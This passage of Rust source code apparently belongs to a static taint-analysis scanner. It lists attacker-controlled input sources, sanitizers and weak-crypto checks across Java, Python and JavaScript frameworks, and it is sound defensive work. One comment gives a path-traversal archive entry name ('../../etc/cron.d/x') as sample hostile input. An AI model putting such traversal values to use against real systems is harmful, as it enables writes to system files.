                "getQueryParams" | "getURI" | "getPath" if ci.recv.ends_with("getRequest()") && ci.file.contains("ServerWebExchange") => Some(SourceHit { channel: "request parameters".into(), weak_random: false }),
                "queryParam" | "pathVariable" | "bodyToMono" | "formData" if ci.recv_is(&["ServerRequest"], &[]) => Some(SourceHit { channel: lit("request parameter"), weak_random: false }),
                // Vaadin: what the user typed; the parameters of the address
                "getValue" if ci.file.contains("com.vaadin.flow.component") && ci.recv_is(&["TextField", "TextArea", "EmailField", "PasswordField", "ComboBox", "Input", "ComponentValueChangeEvent"], &[]) => {
                    Some(SourceHit { channel: "a form field".into(), weak_random: false })
                }
                "getQueryParameters" | "getRouteParameters" if ci.file.contains("com.vaadin.flow.router") => Some(SourceHit { channel: "the page address".into(), weak_random: false }),
                // predictable numbers: commons-lang's RandomStringUtils, ThreadLocalRandom
                "randomAlphanumeric" | "randomNumeric" | "randomAlphabetic" if ci.recv.ends_with("RandomStringUtils") => Some(SourceHit { channel: format!("RandomStringUtils.{n}()"), weak_random: true }),
                "nextInt" | "nextLong" | "ints" if ci.recv.ends_with("ThreadLocalRandom.current()") => Some(SourceHit { channel: "ThreadLocalRandom".into(), weak_random: true }),
                "incrementAndGet" | "getAndIncrement" | "addAndGet" if ci.recv_is(&["AtomicLong", "AtomicInteger", "LongAdder"], &[]) => Some(SourceHit { channel: "a counter".into(), weak_random: true }),
                "random" if ci.full_is(&["Math.random"]) => Some(SourceHit { channel: "Math.random()".into(), weak_random: true }),
                // an archive entry's name is whatever the archive's author wrote (`../../etc/cron.d/x`)
                "getName" if ci.recv_ty.map_or(false, |t| t.contains("ZipEntry") || t.contains("ArchiveEntry") || t.contains("JarEntry") || t.contains("TarArchiveEntry"))
                    || ci.recv.to_ascii_lowercase().ends_with("entry") || ci.recv == "e" && ci.file.contains("ZipEntry") =>
                {
                    Some(SourceHit { channel: "an archive entry name".into(), weak_random: false })
                }
                _ => None,
            }
        }
        Lang::Python => {
            let reqish = ci.recv.starts_with("request.") || ci.recv == "request";
            match n {
                "get" | "getlist" | "get_json" | "get_data" if reqish => Some(SourceHit { channel: lit("request parameter"), weak_random: false }),
                // Tornado RequestHandler arguments and cookies
                "get_argument" | "get_arguments" | "get_body_argument" | "get_body_arguments" | "get_query_argument" | "get_query_arguments" | "get_cookie"
                    if ci.recv == "self" && ci.file.contains("tornado") =>
                {
                    Some(SourceHit { channel: format!("a request argument ({n}())"), weak_random: false })
                }
                "input" if ci.full == "input" => None,
                // every module-level function of `random` is the Mersenne Twister (not `random.SystemRandom()`)
            _ if ci.recv == "random" && !matches!(n, "seed" | "SystemRandom" | "getstate" | "setstate" | "Random") => {
                    Some(SourceHit { channel: format!("random.{n}()"), weak_random: true })
                }
                _ => None,
            }
        }
        _ => {
            let reqish = ci.recv_is(&[], &["req", "request", "ctx.request"]);
            match n {
                "get" | "header" | "param" if reqish && ci.recv != "request" => Some(SourceHit { channel: lit("request field"), weak_random: false }),
                // the Fetch API Request (Next.js, Remix, Hono, workers): await request.json() / formData() / text()
                "json" | "formData" | "text" | "arrayBuffer" | "blob" if ci.recv_is(&[], &["req", "request", "c.req", "ctx.req"]) => {
                    Some(SourceHit { channel: format!("the request body ({n}())"), weak_random: false })
                }
                // Next.js: (await cookies()).get('name'), (await headers()).get('name')
                "get" | "getAll" if ci.file.contains("next/headers") && { let r = ci.recv.to_ascii_lowercase(); r.contains("cookie") || r.contains("header") } => {
                    let r = ci.recv.to_ascii_lowercase();
                    Some(SourceHit { channel: if r.contains("cookie") { "a cookie (cookies())".into() } else { "an HTTP header (headers())".into() }, weak_random: false })
                }
                // Fastify multipart: await req.file() (its fields, filename, stream), req.files(), req.parts(), req.saveRequestFiles()
                "file" | "files" | "parts" | "saveRequestFiles" if ci.recv_is(&[], &["req", "request"]) => {
                    Some(SourceHit { channel: format!("an uploaded form ({n}())"), weak_random: false })
                }
                "random" if ci.full == "Math.random" => Some(SourceHit { channel: "Math.random()".into(), weak_random: true }),
                _ => None,
            }
        }
    }
}

/// Attacker input reached through a property/attribute read (`req.query.id`, `request.args`).
pub fn source_member(lang: Lang, text: &str) -> Option<String> {
    let t: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    // class-based views and request wrappers: self.request.GET, self.request.form
    // module-qualified access to the flask request global: flask.request.args, flask.request.form
    let t = if lang == Lang::Python {
        let t = t.strip_prefix("self.").map(|x| x.to_string()).unwrap_or(t);
        t.strip_prefix("flask.").map(|x| x.to_string()).unwrap_or(t)
    } else {
        t
    };
    match lang {
        Lang::Python => {
            for (p, what) in [
                ("request.args", "query parameters"),
                ("request.form", "form fields"),
                ("request.values", "request values"),
                ("request.json", "the JSON body"),
                ("request.data", "the request body"),
                ("request.cookies", "cookies"),
                ("request.headers", "HTTP headers"),
                ("request.files", "uploaded files"),
                ("request.FILES", "uploaded files"),
                ("request.GET", "query parameters"),
                ("request.POST", "form fields"),
                ("request.body", "the request body"),
                ("request.COOKIES", "cookies"),
                ("request.META", "request headers"),
                ("request.query_params", "query parameters"),
                ("request.path_params", "path parameters"),
                ("request.path", "the request path"),
                ("request.query_string", "the query string"),
                ("request.full_path", "the request path"),
                ("request.url", "the request URL"),
                // aiohttp
                ("request.match_info", "path parameters"),
                ("request.query", "query parameters"),
                ("request.rel_url", "the request URL"),
                ("request.raw_path", "the request path"),
                ("request.path_qs", "the request path"),
            ] {
                if t == p || t.starts_with(&format!("{p}.")) || t.starts_with(&format!("{p}[")) {
                    return Some(what.to_string());
                }
            }
            None
        }
        Lang::Java => None,
        _ => {
            for base in ["req", "request", "ctx.request", "ctx"] {
                for (p, what) in [
                    ("query", "query parameter"),
                    ("body", "body field"),
                    ("params", "path parameter"),
                    ("cookies", "cookie"),
                    ("signedCookies", "cookie"),
                    ("headers", "HTTP header"),
                    ("url", "the request URL"),
                    ("originalUrl", "the request URL"),
                    ("path", "the request path"),
                    ("hostname", "the Host header"),
                    ("nextUrl", "the request URL"),
                    ("files", "uploaded file"),
                    ("file", "uploaded file"),
                ] {
                    let pre = format!("{base}.{p}");
                    if t == pre || t.starts_with(&format!("{pre}.")) || t.starts_with(&format!("{pre}[")) {
                        let field = t[pre.len()..].trim_start_matches('.').trim_start_matches('[').trim_end_matches(']').trim_matches('\'').trim_matches('"');
                        let field = field.split(['.', '[']).next().unwrap_or("");
                        return Some(if field.is_empty() {
                            what.to_string()
                        } else if what.starts_with("the ") {
                            format!("{what} (`{field}`)")
                        } else {
                            format!("the `{field}` {what}")
                        });
                    }
                }
            }
            for (p, what) in [
                ("location.hash", "the URL fragment"),
                ("location.search", "the URL query"),
                ("location.href", "the page URL"),
                ("window.location.hash", "the URL fragment"),
                ("window.location.search", "the URL query"),
                ("document.URL", "the page URL"),
                ("document.referrer", "the referrer"),
                ("window.name", "window.name"),
            ] {
                if t == p || t.starts_with(&format!("{p}.")) {
                    return Some(what.to_string());
                }
            }
            None
        }
    }
}

/// Attacker-controlled attributes on a stdlib `http.server` / `socketserver` request handler
/// (`self.path`, `self.headers`, `self.rfile`, the raw request line). These are safe to treat as
/// sources ONLY inside a handler subclass — the caller gates this on the enclosing class's bases,
/// so bare `.path` / `.headers` elsewhere stay untainted and precision holds.
pub fn stdlib_http_handler_member(text: &str) -> Option<&'static str> {
    let t: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    for (p, what) in [
        ("self.path", "the request path"),
        ("self.headers", "HTTP headers"),
        ("self.rfile", "the request body"),
        ("self.requestline", "the request line"),
        ("self.raw_requestline", "the request line"),
    ] {
        if t == p || t.starts_with(&format!("{p}.")) || t.starts_with(&format!("{p}[")) {
            return Some(what);
        }
    }
    None
}

/// Taint classes a call removes from its input. `None` = not a sanitizer.
pub fn sanitizer(ci: &CallInfo) -> Option<u32> {
    use class::*;
    let n = ci.name;
    let f = ci.full;
    let all = INPUT | SECRET_CTX;
    // an app's own HTML escaper (escape_for_html, html_escape, escapeHtmlAttr): it cleans what goes through it
    let low = n.to_ascii_lowercase();
    if low.contains("escape") && (low.contains("html") || low.contains("xml")) && !low.contains("unescape") {
        return Some(XSS);
    }
    // an app's own filter / query escaper (escapeLdapFilter, ldapEscape, escapeXPathString, quoteXPath)
    if (low.contains("escape") || low.contains("encode") || low.contains("quote") || low.contains("sanitiz")) && !low.contains("unescape") {
        if low.contains("ldap") || low.contains("filter") {
            return Some(LDAP);
        }
        if low.contains("xpath") {
            return Some(XPATH);
        }
    }
    // an app's own file-name cleaner (sanitizeFileName, safe_path, cleanFilename)
    if (low.contains("sanitiz") || low.contains("safe") || low.contains("clean") || low.contains("secure")) && (low.contains("file") || low.contains("path") || low.contains("name")) && !low.contains("unsafe") {
        return Some(PATH);
    }
    match ci.lang {
        Lang::Java => match n {
            "encodeForHTML" | "encodeForHTMLAttribute" | "encodeForJavaScript" | "encodeForCSS" | "escapeHtml" | "escapeHtml4" | "htmlEscape" | "forHtml"
            | "forHtmlContent" | "forHtmlAttribute" | "escapeXml" => Some(XSS),
            "encodeForSQL" => Some(SQL),
            "encodeForLDAP" | "encodeForDN" | "filterEncode" => Some(LDAP),
            "encodeForXPath" => Some(XPATH),
            "encodeForOS" => Some(CMD),
            "encodeForURL" => Some(XSS | PATH | CMD | SQL | LDAP | XPATH),
            "encode" if f.ends_with("URLEncoder.encode") => Some(XSS | PATH | CMD | SQL | LDAP | XPATH),
            "parseInt" | "parseLong" | "parseDouble" | "parseFloat" | "parseBoolean" | "parseShort" | "parseByte" => Some(all & !SECRET_CTX & !SIZE),
            "valueOf" if ["Integer", "Long", "Double", "Float", "Boolean", "Short"].iter().any(|t| f.ends_with(&format!("{t}.valueOf"))) => Some(all & !SECRET_CTX & !SIZE),
            "fromString" if f.ends_with("UUID.fromString") => Some(all),
            "getName" if f.ends_with("FilenameUtils.getName") => Some(PATH),
            // the last part of a path cannot climb out of a folder
            "getName" if ci.recv_ty == Some("File") => Some(PATH),
            "getFileName" => Some(PATH),
            // where the framework put the upload, not where the client says
            "uploadedFile" | "filePath" => Some(PATH),
            "normalize" if f.ends_with("FilenameUtils.normalize") => None,
            _ => None,
        },
        Lang::Python => match n {
            "int" | "float" | "bool" if f == n => Some(all & !SECRET_CTX & !SIZE),
            "UUID" => Some(all),
            "escape" | "clean" | "linkify" => Some(XSS),
            "quote" if f == "shlex.quote" || f == "pipes.quote" || f == "quote" && ci.file.contains("shlex") => Some(CMD),
            "quote" | "quote_plus" if f.contains("parse") || f.contains("urllib") => Some(XSS | PATH | CMD | SQL),
            "basename" | "splitext" if f.ends_with("path.basename") || f.ends_with("path.splitext") => Some(PATH),
            // a pydantic model's dump has the schema's fields only
            "model_dump" | "dict" if !ci.recv.is_empty() && ci.recv != "request" && !ci.recv.starts_with("request.") => Some(MASS),
            "secure_filename" => Some(PATH),
            // the address of one of the app's own routes
            "url_for" | "reverse" => Some(REDIRECT | SSRF),
            "dumps" if ci.recv == "json" => Some(LOG),
            "min" if f == n => Some(SIZE),
            "repr" if f == n => Some(LOG),
            "escape_filter_chars" | "escape_dn_chars" => Some(LDAP),
            "literal_eval" => Some(CODE),
            // Jinja2 autoescapes template data; jsonify answers application/json
            "render_template" | "jsonify" if f == n || f.starts_with("flask.") => Some(XSS),
            _ => None,
        },
        _ => match n {
            "parseInt" | "parseFloat" | "Number" | "Boolean" | "isNaN" => Some(all & !SECRET_CTX & !SIZE),
            "encodeURIComponent" => Some(XSS | PATH | CMD | REDIRECT | SSRF | LOG),
            "stringify" if ci.recv == "JSON" => Some(LOG),
            "min" if ci.recv == "Math" => Some(SIZE),
            "clamp" => Some(SIZE),
            "escape" | "escapeHtml" | "encode" | "sanitize" | "sanitizeHtml" | "xss" | "filterXSS" | "escapeHTML" | "htmlEscape" => Some(XSS),
            "basename" | "extname" if ci.recv == "path" => Some(PATH),
            // a chosen set of fields: lodash/underscore pick, a schema that drops unknown keys (zod, valibot)
            "pick" if ci.recv == "_" || ci.recv == "lodash" || ci.recv.is_empty() => Some(MASS),
            "parse" | "parseAsync" | "safeParse" | "safeParseAsync" if !ci.recv.is_empty() && ci.recv != "JSON" && ci.recv != "qs" && ci.recv != "querystring" && ci.recv != "url" => Some(MASS),
            "escapeId" | "format" if ci.recv == "mysql" || ci.recv == "SqlString" || ci.recv == "sqlstring" => Some(SQL),
            "quote" if ci.recv == "shellescape" || ci.recv.contains("shell") => Some(CMD),
            "String" => Some(NOSQL),
            _ => None,
        },
    }
}

/// Database lookups (ORM reads, cursor fetches): the result is stored data chosen by the
/// arguments, not made of them. Names that only ORMs use, plus Django/SQLAlchemy managers.
pub fn lookup_result(ci: &CallInfo) -> bool {
    let n = ci.name;
    let orm = matches!(
        n,
        "findUnique" | "findUniqueOrThrow" | "findFirst" | "findFirstOrThrow" | "findMany" | "findOne" | "findById" | "findByPk" | "findAll"
            | "findOneBy" | "findBy" | "findOneOrFail" | "findOneByOrFail" | "findAndCountAll" | "findAndCount" | "findByIdAndUpdate"
            | "findOneAndUpdate" | "findByIdAndDelete" | "findOneAndDelete" | "get_object_or_404" | "get_list_or_404" | "first_or_404"
            | "get_or_404" | "fetchone" | "fetchall" | "fetchmany"
    );
    let manager = ci.lang == Lang::Python && matches!(n, "get" | "filter" | "first" | "all" | "exclude") && (ci.recv.ends_with(".objects") || ci.recv.contains(".objects.") || ci.recv.ends_with(".query") || ci.recv.contains(".query."));
    orm || manager
}

/// Database writes whose arguments name the fields stored (ORM create/update/save, Django managers).
pub fn db_write(ci: &CallInfo) -> bool {
    let n = ci.name;
    if ci.lang == Lang::Python {
        return matches!(n, "create" | "update" | "get_or_create" | "update_or_create") && (ci.recv.ends_with(".objects") || ci.recv.contains(".objects."));
    }
    ci.lang != Lang::Java
        && matches!(n, "create" | "createMany" | "update" | "updateMany" | "upsert" | "insert" | "insertOne" | "insertMany" | "save" | "updateOne" | "findByIdAndUpdate" | "findOneAndUpdate" | "bulkCreate" | "build")
        && !ci.recv.is_empty()
}

/// Calls whose result carries no attacker-controlled characters (lengths, booleans, hashes).
pub fn safe_result(ci: &CallInfo) -> bool {
    let n = ci.name;
    match ci.lang {
        Lang::Java => matches!(
            n,
            "length" | "size" | "isEmpty" | "equals" | "equalsIgnoreCase" | "contains" | "containsKey" | "startsWith" | "endsWith" | "indexOf" | "lastIndexOf"
                | "hashCode" | "compareTo" | "matches" | "hasMoreElements" | "hasNext" | "booleanValue" | "intValue" | "getClass" | "isNull" | "exists"
                | "isDirectory" | "getContentLength" | "getMethod" | "digest" | "getSession" | "getWriter" | "getOutputStream"
        ) || (ci.recv.contains("MessageDigest") && n == "getInstance"),
        Lang::Python => matches!(n, "len" | "isinstance" | "startswith" | "endswith" | "isdigit" | "isalnum" | "isnumeric" | "isdecimal" | "exists" | "isfile" | "isdir" | "count" | "index" | "find" | "hexdigest" | "digest"),
        _ => matches!(n, "includes" | "startsWith" | "endsWith" | "indexOf" | "lastIndexOf" | "test" | "has" | "isArray" | "hasOwnProperty" | "digest" | "localeCompare"),
    }
}

/// Weak crypto / hash checks on a call with a constant algorithm argument.
pub fn crypto_check(ci: &CallInfo, alg: &str) -> Option<&'static str> {
    let a = alg.trim().to_ascii_uppercase();
    let weak_hash = |a: &str| matches!(a, "MD2" | "MD4" | "MD5" | "SHA" | "SHA1" | "SHA-1");
    let weak_cipher = |a: &str| {
        let base = a.split('/').next().unwrap_or("");
        let mode = a.split('/').nth(1).unwrap_or("");
        matches!(base, "DES" | "DESEDE" | "TRIPLEDES" | "3DES" | "RC2" | "RC4" | "ARCFOUR" | "BLOWFISH") || mode == "ECB" || (base == "AES" && !a.contains('/'))
    };
    match ci.lang {
        Lang::Java => match ci.name {
            "getInstance" if ci.full.ends_with("MessageDigest.getInstance") && weak_hash(&a) => Some("weak-hash"),
            "getInstance" if ci.full.ends_with("Cipher.getInstance") && weak_cipher(&a) => Some("weak-crypto"),
            // a key generator names no mode: only the algorithm itself can be weak
            "getInstance" if ci.full.ends_with("KeyGenerator.getInstance") && weak_cipher(&a) && !a.starts_with("AES") => Some("weak-crypto"),
            _ => None,
        },
        Lang::Python => match ci.name {
            "new" if ci.full == "hashlib.new" && weak_hash(&a.replace('_', "-")) => Some("weak-hash"),
            _ => None,
        },
        _ => match ci.name {
            "createHash" if weak_hash(&a) => Some("weak-hash"),
            "createCipheriv" | "createCipher" if a.starts_with("DES") || a.contains("ECB") || a.starts_with("RC4") || a.starts_with("BF") => Some("weak-crypto"),
            _ => None,
        },
    }
}
